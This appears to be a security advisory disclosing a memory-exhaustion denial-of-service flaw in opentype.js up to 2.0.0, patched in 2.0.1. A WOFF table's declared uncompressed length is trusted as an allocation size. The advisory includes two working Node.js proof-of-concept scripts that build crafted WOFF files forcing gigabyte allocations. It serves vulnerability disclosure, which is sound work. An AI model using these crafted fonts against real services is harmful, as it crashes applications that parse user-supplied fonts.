---
title: Uncontrolled Memory Allocation (DoS) when parsing crafted WOFF font tables
summary: A 64-byte WOFF font can claim it unpacks to 3 GB, and opentype.js sets that much memory aside before checking, so any app that opens other people's fonts can be crashed.
ghsa: GHSA-mmmf-62v6-9v95
repo: opentypejs/opentype.js
severity: high
cvss: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H
score: 7.5
cwes: [CWE-789]
ecosystem: npm
packages:
  - { name: opentype.js, affected: '<= 2.0.0', patched: 2.0.1 }
fixes:
  - https://github.com/opentypejs/opentype.js/commit/2a0d2123b03ef875afff6ecec7dee89c74f73567
credits:
  - { login: salemalem, role: reporter }
  - { login: KarimTantawey, role: reporter }
  - { login: joszamama, role: reporter }
  - { login: NotAFlightRisk, role: reporter }
  - { login: salemalem, role: remediation_developer }
  - { login: fdb, role: remediation_developer }
  - { login: fdb, role: coordinator }
timeline:
  - { date: 2026-10-02, event: reported, note: by us as GHSA-j6wc-362r-vjv5 }
  - { date: 2026-12-09, event: triaged }
  - { date: 2026-12-10, event: patched }
  - { date: 2026-12-10, event: released, note: 2.0.1 }
  - { date: 2026-12-14, event: published }
links:
  - { label: 2.0.1 release notes, url: 'https://github.com/opentypejs/opentype.js/releases/tag/2.0.1' }
---

## Summary

opentype.js allocates a `Uint8Array` sized from an attacker-controlled 32-bit length field in a WOFF table directory entry, before any validation against the actual file size. A 64-byte WOFF file with a spoofed `origLength` (e.g. 3,000,000,000) forces an instant ~3 GB allocation, exhausting memory and causing an out-of-memory crash / denial of service in any app that parses untrusted fonts.

## Details

WOFF parsing reads `origLength` directly from the untrusted table directory and later uses it, unchecked, as an allocation size.

`src/opentype.mjs`, `parseWOFFTableEntries()`:

```js
const compLength = parse.getULong(data, p + 8);
const origLength = parse.getULong(data, p + 12);
...
tableEntries.push({tag, offset, compression,
    compressedLength: compLength, length: origLength});
```

`src/opentype.mjs`, `uncompressTable()` (line ~112):

```js
const outBuffer = new Uint8Array(tableEntry.length);  // attacker-controlled
inflate(inBuffer, outBuffer);
```

`tableEntry.length` is the raw `origLength` from the file. It is never bounded against the remaining file size or any maximum. By setting `origLength` to a huge value while keeping `compLength` tiny, an attacker makes `new Uint8Array(length)` eagerly allocate gigabytes. The allocation happens before `inflate` runs, so it fires even when decompression or later header validation ultimately throws.

## Proof of concept

```js
const zlib = require('zlib');
const opentype = require('opentype.js');

// 64-byte WOFF: header (44) + one table dir entry (20)
const b = Buffer.alloc(64);
b.write('wOFF', 0);
b.writeUInt32BE(0x00010000, 4);  // flavor
b.writeUInt32BE(74, 8);          // length
b.writeUInt16BE(1, 12);          // numTables
b.writeUInt16BE(0, 14);
b.writeUInt32BE(1000, 16);       // totalSfntSize
b.writeUInt16BE(1, 20); b.writeUInt16BE(0, 22);
b.writeUInt32BE(0, 24); b.writeUInt32BE(0, 28); b.writeUInt32BE(0, 32);
b.writeUInt32BE(0, 36); b.writeUInt32BE(0, 40);
b.write('head', 44);
b.writeUInt32BE(64, 48);         // offset
b.writeUInt32BE(10, 52);         // compLength (tiny)
b.writeUInt32BE(3000000000, 56); // origLength ~3 GB
b.writeUInt32BE(0, 60);
const f = Buffer.concat([b, zlib.deflateSync(Buffer.alloc(10))]);

console.log('external before:', process.memoryUsage().external);
try { opentype.parse(f.buffer.slice(f.byteOffset, f.byteOffset + f.byteLength)); }
catch (e) {
  console.log('external after:', process.memoryUsage().external, '| threw:', e.message);
}

// Output:
//   external before: ~2 MB
//   external after: ~3.00 GB  | threw: Font header has wrong magic number.
// The ~3 GB allocation completes in a few ms before the parse error is raised.
```

## Impact

Any Node.js or browser application that parses untrusted or user-supplied fonts with opentype.js (font previewers, upload handlers, document/PDF pipelines, SSR rendering) can be crashed by a tiny request. A single 64-byte file triggers a multi-gigabyte allocation and an out-of-memory process crash, a remotely triggerable denial of service. No authentication or interaction is required.

## Our report

When opentype.js reads a WOFF font, each table's decompression buffer is sized from a length field in the font itself (`origLength`), with no cap and no check against the file size. A small WOFF can declare a huge uncompressed length for a compressed table, so `opentype.parse()` allocates that many bytes and inflates a tiny deflate stream into them. A ~1 MB file drives the parser to ~1 GB of resident memory; the declared length is a 32-bit field, so a single table can demand up to 4.29 GB and kill the process with an out-of-memory abort that the caller cannot catch.

Any code that calls `opentype.parse()` or `opentype.load()` on a font from an untrusted source - font upload, preview, subsetting or conversion services - can be driven to exhaust memory by one small WOFF. No non-default option is needed: WOFF is a supported input format and the allocation happens while the first compressed table is processed, before any outline is read. Large declared lengths abort the process on out-of-memory, which a `try`/`catch` around the parse cannot recover from.

## Our proof of concept

Reproduced against `opentype.js` 2.0.0 installed from npm.

```js
// build a WOFF with one cmap table: a zlib run of 1e9 zero bytes,
// compLength = ~1 MB, origLength (declared uncompressed size) = 1e9
const fs = require('fs'), zlib = require('zlib');
const comp = zlib.deflateSync(Buffer.alloc(1_000_000_000));      // ~1 MB
const entry = Buffer.alloc(20);
entry.write('cmap', 0);
entry.writeUInt32BE(64, 4);                 // offset
entry.writeUInt32BE(comp.length, 8);        // compLength
entry.writeUInt32BE(1_000_000_000, 12);     // origLength  <-- attacker controls this
const hdr = Buffer.alloc(44);
hdr.write('wOFF', 0); hdr.writeUInt32BE(0x00010000, 4);
hdr.writeUInt32BE(44 + 20 + comp.length, 8); hdr.writeUInt16BE(1, 12);
const woff = Buffer.concat([hdr, entry, comp]);

const opentype = require('opentype.js');
opentype.parse(woff.buffer.slice(woff.byteOffset, woff.byteOffset + woff.byteLength));
// process RSS climbs to ~1062 MB (from ~60 MB) over ~6.5 s, then the table is rejected
```

`uncompressTable` runs `new Uint8Array(tableEntry.length)` on the raw `origLength` and inflates into it; the one sanity check, `outBuffer.byteLength !== tableEntry.length`, compares the buffer against its own constructor argument and is always false. Raising `origLength` toward the 32-bit maximum scales the allocation linearly to 4.29 GB. A normal WOFF parses in ~60 MB, so the growth comes entirely from the declared length.

## Patches

Fixed in 2.0.1. A table is refused if its data runs past the end of the file, or if it claims to unpack to more than zlib could produce from that many bytes. A file's compressed tables also can't add up to more than 128 MB, which you can change with the `maxDecompressedSize` option.
